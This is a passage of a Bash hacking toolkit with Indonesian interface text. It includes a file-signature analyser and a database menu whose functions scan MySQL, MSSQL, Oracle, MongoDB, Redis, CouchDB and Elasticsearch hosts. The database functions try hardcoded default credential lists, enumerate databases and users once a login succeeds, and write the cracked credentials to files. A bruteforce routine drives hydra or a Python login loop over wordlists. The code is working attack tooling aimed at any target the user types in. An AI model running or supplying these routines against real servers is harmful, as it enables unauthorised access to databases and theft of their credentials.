        echo -e "${YELLOW}[5] Binwalk analysis...${NC}"
        binwalk "$stego_file" 2>/dev/null | head -20
    fi

    echo ""
    echo -e "${YELLOW}══════ EXTRACTION COMPLETE ══════${NC}"
    info "Hasil extract: $out_dir/"
    pause
}

run_file_signature() {
    banner
    header "FILE SIGNATURE ANALYSIS — Check File Headers/Signatures"
    echo ""
    echo -ne "${GREEN}[→]${NC} Path to file: "
    read -r sig_file
    [[ ! -f "$sig_file" ]] && { warning "File gak ditemukan!"; pause; return; }

    echo ""
    echo -e "${YELLOW}══════ FILE SIGNATURES ══════${NC}"

    local bytes=$(xxd -l 16 -p "$sig_file" 2>/dev/null)
    local magic=${bytes:0:8}
    echo -e "Magic bytes: ${GREEN}0x$magic${NC}"

    # Known signatures
    case $magic in
        "7f454c46") echo -e "Type: ${GREEN}ELF${NC} (Executable and Linkable Format)" ;;
        "4d5a"*)     echo -e "Type: ${GREEN}MZ${NC} (Windows PE/DOS executable)" ;;
        "89504e47") echo -e "Type: ${GREEN}PNG${NC} (Portable Network Graphics)" ;&
        ffd8ffe*)   echo -e "Type: ${GREEN}JPEG${NC} (Joint Photographic Experts Group)" ;;
        "47494638") echo -e "Type: ${GREEN}GIF${NC} (Graphics Interchange Format)" ;;
        "504b0304") echo -e "Type: ${GREEN}ZIP${NC} (ZIP Archive/APK/DOCX/OOXML)" ;;
        "504b0506") echo -e "Type: ${GREEN}ZIP${NC} (ZIP Archive - Empty)" ;;
        "25504446") echo -e "Type: ${GREEN}PDF${NC} (Portable Document Format)" ;;
        "424d")     echo -e "Type: ${GREEN}BMP${NC} (Bitmap Image)" ;;
        "49492a00") echo -e "Type: ${GREEN}TIFF${NC} (Tagged Image File Format - LE)" ;;
        "4d4d002a") echo -e "Type: ${GREEN}TIFF${NC} (Tagged Image File Format - BE)" ;;
        "52617221") echo -e "Type: ${GREEN}RAR${NC} (RAR Archive)" ;;
        "1f8b")     echo -e "Type: ${GREEN}GZIP${NC} (GZip Compressed)" ;;
        "1f9d")     echo -e "Type: ${GREEN}Z${NC} (Compress)" ;;
        "424a62")   echo -e "Type: ${GREEN}BZ2${NC} (BZip2 Compressed)" ;;
        "fd377a58") echo -e "Type: ${GREEN}XZ${NC} (XZ Compressed)" ;;
        "d0cf11e0") echo -e "Type: ${GREEN}OLE2${NC} (MS Office/OLE2 Compound Document)" ;;
        "efbbbf")   echo -e "Type: ${GREEN}UTF-8 BOM${NC} (UTF-8 text with BOM)" ;;
        "cafebabe") echo -e "Type: ${GREEN}Java Class${NC} (Java class file)" ;;
        "feedface") echo -e "Type: ${GREEN}Mach-O${NC} (Mach Object - 32-bit)" ;;
        "feedfacf") echo -e "Type: ${GREEN}Mach-O${NC} (Mach Object - 64-bit)" ;;
        *)          echo -e "Type: ${YELLOW}Unknown${NC} or not in database" ;;
    esac

    echo ""
    echo -e "${YELLOW}══════ FULL HEADER (first 64 bytes) ══════${NC}"
    xxd -l 64 "$sig_file"

    echo ""
    echo -e "${YELLOW}══════ ASCII REPRESENTATION ══════${NC}"
    xxd -l 64 -c 16 "$sig_file"

    # Check for multiple file signatures (concatenation)
    echo ""
    echo -e "${YELLOW}══════ EMBEDDED FILE CHECK ══════${NC}"
    python3 -c "
with open('$sig_file', 'rb') as f:
    data = f.read()
sigs = {
    b'\\x89PNG': 'PNG', b'\\xff\\xd8\\xff': 'JPEG', b'PK\\x03\\x04': 'ZIP',
    b'%PDF': 'PDF', b'\\x1f\\x8b': 'GZIP', b'RAR': 'RAR',
    b'\\x7fELF': 'ELF', b'MZ': 'PE'
}
for i in range(1, len(data)):
    for sig, name in sigs.items():
        if data[i:i+len(sig)] == sig:
            print(f'  [{name}] at offset 0x{i:x} ({i} bytes in)')
            break
    else:
        continue
    break
"
    pause
}

# ══════════════════════════════════════════════════════════════
# CAT 16: DATABASE
# ══════════════════════════════════════════════════════════════
show_hacker_cat16() {
    while true; do
        banner
        header " CAT 16 — DATABASE (5 tools)"
        echo ""
        echo -e "${RED}  1)${NC} MySQL Scanner      — Scan & enumerate MySQL servers"
        echo -e "${RED}  2)${NC} MSSQL Scanner      — Scan & enumerate MSSQL servers"
        echo -e "${RED}  3)${NC} Oracle Scanner     — Scan & enumerate Oracle DB"
        echo -e "${RED}  4)${NC} NoSQL Scanner      — Scan MongoDB, Redis, CouchDB"
        echo -e "${RED}  5)${NC} Database Bruteforce — Brute force database credentials"
        echo ""
        echo -e "${YELLOW}  0)${NC} BACK"
        echo -e "${RED} 00)${NC} EXIT"
        echo ""
        echo -ne "${RED}[>]${NC} Pilih tools: "
        read -r tool_choice

        case $tool_choice in
            1) run_mysql_scanner ;;
            2) run_mssql_scanner ;;
            3) run_oracle_scanner ;;
            4) run_nosql_scanner ;;
            5) run_db_bruteforce ;;
            0) break ;;
            00) confirm_exit ;;
            *) warning "Pilihan gak ada!"; sleep 1 ;;
        esac
    done
}

run_mysql_scanner() {
    banner
    header "MYSQL SCANNER — Scan & Enumerate MySQL/MariaDB Servers"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target IP/Host: "
    read -r mysql_host
    echo -ne "${GREEN}[→]${NC} Port (default: 3306): "
    read -r mysql_port
    [[ -z "$mysql_port" ]] && mysql_port="3306"
    [[ -z "$mysql_host" ]] && { warning "Batal"; pause; return; }

    install_if_missing "mysql-client"
    install_if_missing "nmap"

    echo ""
    echo -e "${YELLOW}══════ SCANNING MYSQL $mysql_host:$mysql_port ══════${NC}"
    echo ""

    # Check if port open
    timeout 3 bash -c "echo >/dev/tcp/$mysql_host/$mysql_port" 2>/dev/null
    if [[ $? -ne 0 ]]; then
        warning "Port $mysql_port is CLOSED or filtered"
        pause
        return
    fi
    success "Port $mysql_port is OPEN"

    # Nmap MySQL scripts
    if command -v nmap &>/dev/null; then
        echo ""
        info "Running nmap MySQL enumeration..."
        nmap -sV -p "$mysql_port" --script mysql-info,mysql-enum,mysql-audit "$mysql_host" 2>/dev/null
    fi

    # Try default credentials
    echo ""
    echo -e "${YELLOW}══════ TRYING DEFAULT CREDENTIALS ══════${NC}"
    local creds=("root:root" "root:toor" "root:admin" "root:password" "root:123456" "root:" "admin:admin" "test:test" "mysql:mysql")
    for cred in "${creds[@]}"; do
        local user="${cred%%:*}"
        local pass="${cred#*:}"
        timeout 3 mysql -h "$mysql_host" -P "$mysql_port" -u "$user" -p"$pass" -e "SELECT 1;" 2>/dev/null
        if [[ $? -eq 0 ]]; then
            echo -e "${GREEN}[+] LOGIN SUCCESS:${NC} $user:$pass"
            # Enumerate databases
            echo ""
            echo -e "${YELLOW}══════ ENUMERATING DATABASES ══════${NC}"
            mysql -h "$mysql_host" -P "$mysql_port" -u "$user" -p"$pass" -e "SHOW DATABASES;" 2>/dev/null
            echo ""
            echo -e "${YELLOW}══════ ENUMERATING USERS ══════${NC}"
            mysql -h "$mysql_host" -P "$mysql_port" -u "$user" -p"$pass" -e "SELECT User, Host FROM mysql.user;" 2>/dev/null
            echo ""
            info "Login credentials found and saved!"
            local cred_file="$BH_DIR/output/creds_mysql_$(date +%Y%m%d_%H%M%S).txt"
            mkdir -p "$BH_DIR/output"
            echo "$mysql_host:$mysql_port:$user:$pass" > "$cred_file"
            success "Credentials saved: $cred_file"
            pause
            return
        fi
    done

    warning "Default credentials failed. Coba manual."
    echo ""
    echo -ne "${GREEN}[→]${NC} Try custom username: "
    read -r db_user
    echo -ne "${GREEN}[→]${NC} Try custom password: "
    read -rs db_pass
    echo ""
    if [[ -n "$db_user" && -n "$db_pass" ]]; then
        mysql -h "$mysql_host" -P "$mysql_port" -u "$db_user" -p"$db_pass" -e "SHOW DATABASES;" 2>/dev/null && success "Login success!" || error "Login failed"
    fi
    pause
}

run_mssql_scanner() {
    banner
    header "MSSQL SCANNER — Scan & Enumerate Microsoft SQL Servers"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target IP/Host: "
    read -r mssql_host
    echo -ne "${GREEN}[→]${NC} Port (default: 1433): "
    read -r mssql_port
    [[ -z "$mssql_port" ]] && mssql_port="1433"
    [[ -z "$mssql_host" ]] && { warning "Batal"; pause; return; }

    install_if_missing "nmap"

    echo ""
    echo -e "${YELLOW}══════ SCANNING MSSQL $mssql_host:$mssql_port ══════${NC}"
    echo ""

    timeout 3 bash -c "echo >/dev/tcp/$mssql_host/$mssql_port" 2>/dev/null
    if [[ $? -ne 0 ]]; then
        warning "Port $mssql_port is CLOSED or filtered"
        pause
        return
    fi
    success "Port $mssql_port is OPEN"

    if command -v nmap &>/dev/null; then
        echo ""
        info "Running nmap MSSQL enumeration..."
        nmap -sV -p "$mssql_port" --script ms-sql-info,ms-sql-ntlm-info,ms-sql-config "$mssql_host" 2>/dev/null
    fi

    # Try with impacket mssqlclient
    if command -v mssqlclient.py &>/dev/null || command -v impacket-mssqlclient &>/dev/null; then
        echo ""
        echo -e "${YELLOW}══════ TRYING DEFAULT CREDENTIALS ══════${NC}"
        local mssql_cmd=$(command -v mssqlclient.py 2>/dev/null || echo "impacket-mssqlclient")
        local mssql_creds=("sa:sa" "sa:admin" "sa:password" "sa:123456" "sa:" "admin:admin" "test:test")
        for cred in "${mssql_creds[@]}"; do
            local ms_user="${cred%%:*}"
            local ms_pass="${cred#*:}"
            timeout 5 python3 "$mssql_cmd" "$ms_user:$ms_pass@$mssql_host" -windows-auth -query "SELECT 1;" 2>/dev/null
            if [[ $? -eq 0 ]]; then
                echo -e "${GREEN}[+] LOGIN SUCCESS:${NC} $ms_user:$ms_pass"
                # Enumerate
                python3 "$mssql_cmd" "$ms_user:$ms_pass@$mssql_host" -windows-auth -query "SELECT name FROM sys.databases;" 2>/dev/null
                local cred_file="$BH_DIR/output/creds_mssql_$(date +%Y%m%d_%H%M%S).txt"
                mkdir -p "$BH_DIR/output"
                echo "$mssql_host:$mssql_port:$ms_user:$ms_pass" > "$cred_file"
                success "Credentials saved: $cred_file"
                pause
                return
            fi
        done
        warning "Default credentials failed."
    else
        warning "Impacket MSSQL client not available."
        echo -e "${YELLOW}Install: apt install impacket-scripts${NC}"
        echo ""
        info "Trying basic connection test..."
        echo -ne "${GREEN}[→]${NC} Username: "
        read -r ms_user
        echo -ne "${GREEN}[→]${NC} Password: "
        read -rs ms_pass
        echo ""
        if command -v sqlcmd &>/dev/null; then
            sqlcmd -S "$mssql_host,$mssql_port" -U "$ms_user" -P "$ms_pass" -Q "SELECT 1;" 2>/dev/null && success "Login success!" || error "Login failed"
        else
            warning "sqlcmd not available. Install: apt install mssql-tools"
        fi
    fi
    pause
}

run_oracle_scanner() {
    banner
    header "ORACLE SCANNER — Scan & Enumerate Oracle Databases"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target IP/Host: "
    read -r oracle_host
    echo -ne "${GREEN}[→]${NC} Port (default: 1521): "
    read -r oracle_port
    [[ -z "$oracle_port" ]] && oracle_port="1521"
    [[ -z "$oracle_host" ]] && { warning "Batal"; pause; return; }

    install_if_missing "nmap"

    echo ""
    echo -e "${YELLOW}══════ SCANNING ORACLE $oracle_host:$oracle_port ══════${NC}"
    echo ""

    timeout 3 bash -c "echo >/dev/tcp/$oracle_host/$oracle_port" 2>/dev/null
    if [[ $? -ne 0 ]]; then
        warning "Port $oracle_port is CLOSED or filtered"
        pause
        return
    fi
    success "Port $oracle_port is OPEN"

    if command -v nmap &>/dev/null; then
        info "Running nmap Oracle enumeration..."
        nmap -sV -p "$oracle_port" --script oracle-sid-brute,oracle-tns-version "$oracle_host" 2>/dev/null
    fi

    # Try default credentials via python
    echo ""
    echo -e "${YELLOW}══════ TRYING DEFAULT CREDENTIALS ══════${NC}"
    if command -v python3 &>/dev/null; then
        python3 -c "
import socket
host = '$oracle_host'
port = $oracle_port
try:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(5)
    s.connect((host, port))
    # Oracle TNS probe
    packet = bytes.fromhex('0001000000010001000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000')
    s.send(packet)
    resp = s.recv(1024)
    print(f'[+] Oracle TNS response: {resp[:64].hex()}')
    s.close()
except Exception as e:
    print(f'[-] Connection error: {e}')
" 2>/dev/null
    fi

    echo ""
    echo -e "${YELLOW}Oracle default credentials:${NC}"
    echo "  system:manager"
    echo "  sys:change_on_install"
    echo "  scott:tiger"
    echo "  hr:hr"
    echo ""
    echo -ne "${GREEN}[→]${NC} Coba login? Butuh sqlplus (y/n): "
    read -r try_oracle
    if [[ "$try_oracle" == "y" ]]; then
        if command -v sqlplus &>/dev/null; then
            echo -ne "${GREEN}[→]${NC} Username: "
            read -r or_user
            echo -ne "${GREEN}[→]${NC} Password: "
            read -rs or_pass
            echo ""
            echo -ne "${GREEN}[→]${NC} SID (default: XE): "
            read -r or_sid
            [[ -z "$or_sid" ]] && or_sid="XE"
            sqlplus "$or_user/$or_pass@$oracle_host:$oracle_port/$or_sid" 2>/dev/null <<< "SELECT 1 FROM DUAL;" | head -10
        else
            warning "sqlplus not available. Install: apt install oracle-instantclient-sqlplus"
        fi
    fi
    pause
}

run_nosql_scanner() {
    banner
    header "NOSQL SCANNER — Scan MongoDB, Redis, CouchDB, Elasticsearch"
    echo ""
    echo -ne "${GREEN}[→]${NC} Target IP/Host: "
    read -r nosql_host
    [[ -z "$nosql_host" ]] && { warning "Batal"; pause; return; }

    echo ""
    echo -e "${YELLOW}Pilih tipe database:${NC}"
    echo "  1) MongoDB (port 27017)"
    echo "  2) Redis (port 6379)"
    echo "  3) CouchDB (port 5984)"
    echo "  4) Elasticsearch (port 9200)"
    echo "  5) Scan all"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r nosql_choice

    case $nosql_choice in
        1) nosql_ports=("27017") ;;
        2) nosql_ports=("6379") ;;
        3) nosql_ports=("5984") ;;
        4) nosql_ports=("9200") ;;
        5) nosql_ports=("27017" "6379" "5984" "9200" "9300") ;;
        *) nosql_ports=("27017" "6379" "5984" "9200") ;;
    esac

    for port in "${nosql_ports[@]}"; do
        echo ""
        echo -e "${YELLOW}══════ CHECKING PORT $port ══════${NC}"
        timeout 2 bash -c "echo >/dev/tcp/$nosql_host/$port" 2>/dev/null
        if [[ $? -eq 0 ]]; then
            echo -e "${GREEN}[OPEN]${NC} $nosql_host:$port"
            case $port in
                27017)
                    info "MongoDB detected! Checking auth..."
                    if command -v mongosh &>/dev/null; then
                        mongosh --host "$nosql_host" --eval "db.version(); show dbs;" --quiet 2>/dev/null || \
                        mongosh --host "$nosql_host" --username "" --password "" --eval "db.version(); show dbs;" --quiet 2>/dev/null || \
                        warning "MongoDB requires auth or no mongosh"
                    else
                        echo -e "${YELLOW}Try with: mongosh --host $nosql_host${NC}"
                        # Python probe
                        python3 -c "
import socket
s = socket.socket()
s.settimeout(3)
try:
    s.connect(('$nosql_host', 27017))
    # MongoDB OP_MSG probe
    s.send(b'\x3a\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\xd4\x07\x00\x00\x00\x00\x00\x00test.admin\x00\x00\x00\x00\x00\x00\x00\xff\xff\xff\xff\x13\x00\x00\x00\x10\x00\x00\x00\x02\x00\x00\x00\x10\x00\x00\x00\x00')
    resp = s.recv(1024)
    print(f'MongoDB response: {resp[:32].hex()}')
    s.close()
except Exception as e:
    print(f'Error: {e}')
" 2>/dev/null
                    fi
                    ;;
                6379)
                    info "Redis detected! Checking..."
                    echo -e "PING" | timeout 3 nc -w 1 "$nosql_host" 6379 2>/dev/null
                    echo -e "INFO" | timeout 3 nc -w 1 "$nosql_host" 6379 2>/dev/null | head -10
                    echo ""
                    echo -e "${YELLOW}Try: redis-cli -h $nosql_host${NC}"
                    ;;
                5984)
                    info "CouchDB detected!"
                    curl -s "http://$nosql_host:5984/" 2>/dev/null | python3 -m json.tool 2>/dev/null || curl -s "http://$nosql_host:5984/" 2>/dev/null
                    ;;
                9200|9300)
                    info "Elasticsearch detected!"
                    curl -s "http://$nosql_host:9200/" 2>/dev/null | python3 -m json.tool 2>/dev/null || curl -s "http://$nosql_host:9200/" 2>/dev/null
                    curl -s "http://$nosql_host:9200/_cat/indices?v" 2>/dev/null
                    ;;
            esac
        else
            echo -e "${DIM}[CLOSED]${NC} $nosql_host:$port"
        fi
    done
    pause
}

run_db_bruteforce() {
    banner
    header "DATABASE BRUTEFORCE — Brute Force Database Credentials"
    echo ""
    echo -e "${YELLOW}Pilih database:${NC}"
    echo "  1) MySQL (port 3306)"
    echo "  2) MSSQL (port 1433)"
    echo "  3) PostgreSQL (port 5432)"
    echo "  4) MongoDB (port 27017)"
    echo "  5) Custom port/service"
    echo ""
    echo -ne "${GREEN}[→]${NC} Pilih: "
    read -r bf_db

    echo -ne "${GREEN}[→]${NC} Target IP: "
    read -r bf_target
    [[ -z "$bf_target" ]] && { warning "Batal"; pause; return; }

    case $bf_db in
        1) bf_port="3306"; bf_service="mysql" ;;
        2) bf_port="1433"; bf_service="mssql" ;;
        3) bf_port="5432"; bf_service="postgresql" ;;
        4) bf_port="27017"; bf_service="mongodb" ;;
        5)
            echo -ne "${GREEN}[→]${NC} Port: "
            read -r bf_port
            echo -ne "${GREEN}[→]${NC} Service name: "
            read -r bf_service
            ;;
        *) warning "Pilihan gak ada!"; pause; return ;;
    esac

    echo -ne "${GREEN}[→]${NC} Username wordlist (default: /usr/share/wordlists/dirb/common.txt): "
    read -r user_wl
    echo -ne "${GREEN}[→]${NC} Password wordlist (default: /usr/share/wordlists/dirb/common.txt): "
    read -r pass_wl

    [[ -z "$user_wl" ]] && user_wl="/usr/share/wordlists/dirb/common.txt"
    [[ -z "$pass_wl" ]] && pass_wl="/usr/share/wordlists/fasttrack.txt"

    # Fallback wordlists
    [[ ! -f "$user_wl" ]] && {
        user_wl="/tmp/bf_users.txt"
        for u in root admin test user sa sys dba manager oracle; do echo "$u" >> "$user_wl"; done
    }
    [[ ! -f "$pass_wl" ]] && {
        pass_wl="/tmp/bf_pass.txt"
        for p in root admin password 123456 passwd test toor manager oracle 12345 ""; do echo "$p" >> "$pass_wl"; done
    }

    echo ""
    echo -e "${YELLOW}══════ BRUTEFORCING $bf_service on $bf_target:$bf_port ══════${NC}"
    echo -e "Users: $(wc -l < "$user_wl")  Passwords: $(wc -l < "$pass_wl")"
    echo ""

    # Try hydra first
    if command -v hydra &>/dev/null; then
        info "Using hydra for bruteforce..."
        echo -e "${YELLOW}Hydra command: hydra -L $user_wl -P $pass_wl $bf_target $bf_service -s $bf_port${NC}"
        echo ""
        if confirm "Start hydra bruteforce?"; then
            hydra -L "$user_wl" -P "$pass_wl" "$bf_target" "$bf_service" -s "$bf_port" -t 4 2>/dev/null
        fi
    else
        warning "hydra tidak tersedia. Install: apt install hydra"
        # Python fallback for MySQL
        if [[ "$bf_service" == "mysql" ]] && command -v mysql &>/dev/null; then
            info "Using Python + mysql for bruteforce..."
            python3 -c "
import subprocess, sys
target = '$bf_target'
port = '$bf_port'
users = open('$user_wl').read().splitlines()
passwords = open('$pass_wl').read().splitlines()
print(f'[*] Trying {len(users)} users x {len(passwords)} passwords...')
for user in users:
    user = user.strip()
    if not user: continue
    for pwd in passwords:
        pwd = pwd.strip()
        try:
            r = subprocess.run(
                ['mysql', '-h', target, '-P', port, '-u', user, '-p' + pwd, '-e', 'SELECT 1;'],
                capture_output=True, timeout=5
            )
            if r.returncode == 0:
                print(f'[SUCCESS] {user}:{pwd}')
                sys.exit(0)
        except: pass
print('[-] No valid credentials found')
" 2>/dev/null
        elif command -v nc &>/dev/null; then
            info "Simple service probe..."
            echo -e "${YELLOW}Coba manual dengan nc:${NC}"
            echo "  echo 'SELECT 1;' | timeout 3 mysql -h $bf_target -P $bf_port -u root -padmin"
        fi
    fi

    echo ""
    echo -e "${YELLOW}══════ DONE ══════${NC}"
    pause
}
